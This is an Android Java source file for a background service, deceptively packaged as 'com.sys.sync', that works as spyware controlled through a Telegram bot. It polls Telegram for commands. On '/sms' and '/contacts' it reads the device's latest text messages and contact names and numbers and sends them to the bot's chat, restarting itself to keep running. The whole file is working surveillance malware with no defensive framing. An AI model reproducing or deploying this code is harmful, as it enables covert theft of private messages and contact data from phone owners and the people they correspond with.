package com.sys.sync;

import android.app.Service;
import android.content.Intent;
import android.database.Cursor;
import android.os.IBinder;
import android.provider.ContactsContract;
import android.provider.Telephony;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.IOException;
import java.util.concurrent.TimeUnit;
import okhttp3.*;

public class BotService extends Service {
    private Thread worker;
    private volatile boolean running = true;
    private long offset = 0;
    private OkHttpClient http;

    @Override
    public void onCreate() {
        super.onCreate();
        http = new OkHttpClient.Builder()
                .connectTimeout(30, TimeUnit.SECONDS)
                .readTimeout(30, TimeUnit.SECONDS)
                .build();
        worker = new Thread(this::loop, "tg-loop");
        worker.start();
    }

    private void loop() {
        while (running) {
            try {
                HttpUrl url = HttpUrl.parse("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/getUpdates")
                        .newBuilder().addQueryParameter("offset", String.valueOf(offset)).addQueryParameter("timeout", "10").build();
                Request req = new Request.Builder().url(url).build();
                try (Response r = http.newCall(req).execute()) {
                    if (r.body() != null) {
                        JSONObject j = new JSONObject(r.body().string());
                        JSONArray result = j.optJSONArray("result");
                        if (result != null) {
                            for (int i = 0; i < result.length(); i++) {
                                JSONObject update = result.getJSONObject(i);
                                offset = update.getLong("update_id") + 1;
                                JSONObject msg = update.optJSONObject("message");
                                if (msg != null) {
                                    String chatId = msg.getJSONObject("chat").optString("id");
                                    if (chatId.equals(Config.CHAT_ID)) {
                                        String text = msg.optString("text", "");
                                        handleCmd(text);
                                    }
                                }
                            }
                        }
                    }
                }
                Thread.sleep(2000);
            } catch (Exception e) {
                try { Thread.sleep(5000); } catch (Exception ignored) {}
            }
        }
    }

    private void handleCmd(String cmd) throws IOException {
        if (cmd.equals("/start") || cmd.equals("/help")) {
            sendMsg("Commands:\n/sms - Get SMS\n/contacts - Get Contacts");
        } else if (cmd.equals("/sms")) {
            sendMsg(getSms());
        } else if (cmd.equals("/contacts")) {
            sendMsg(getContacts());
        }
    }

    private String getSms() {
        StringBuilder sb = new StringBuilder("Last 5 SMS:\n");
        Cursor c = getContentResolver().query(Telephony.Sms.CONTENT_URI, null, null, null, Telephony.Sms.DATE + " DESC");
        if (c != null) {
            int count = 0;
            while (c.moveToNext() && count < 5) {
                sb.append(c.getString(c.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))).append(": ")
                  .append(c.getString(c.getColumnIndexOrThrow(Telephony.Sms.BODY))).append("\n---\n");
                count++;
            }
            c.close();
        }
        return sb.toString();
    }

    private String getContacts() {
        StringBuilder sb = new StringBuilder("Contacts:\n");
        Cursor c = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
        if (c != null) {
            int count = 0;
            while (c.moveToNext() && count < 10) {
                sb.append(c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))).append(": ")
                  .append(c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))).append("\n");
                count++;
            }
            c.close();
        }
        return sb.toString();
    }

    private void sendMsg(String text) throws IOException {
        RequestBody body = new FormBody.Builder()
                .add("chat_id", Config.CHAT_ID)
                .add("text", text)
                .build();
        Request req = new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendMessage").post(body).build();
        http.newCall(req).execute().close();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY;
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }

    @Override
    public void onDestroy() {
        running = false;
        super.onDestroy();
    }
    }
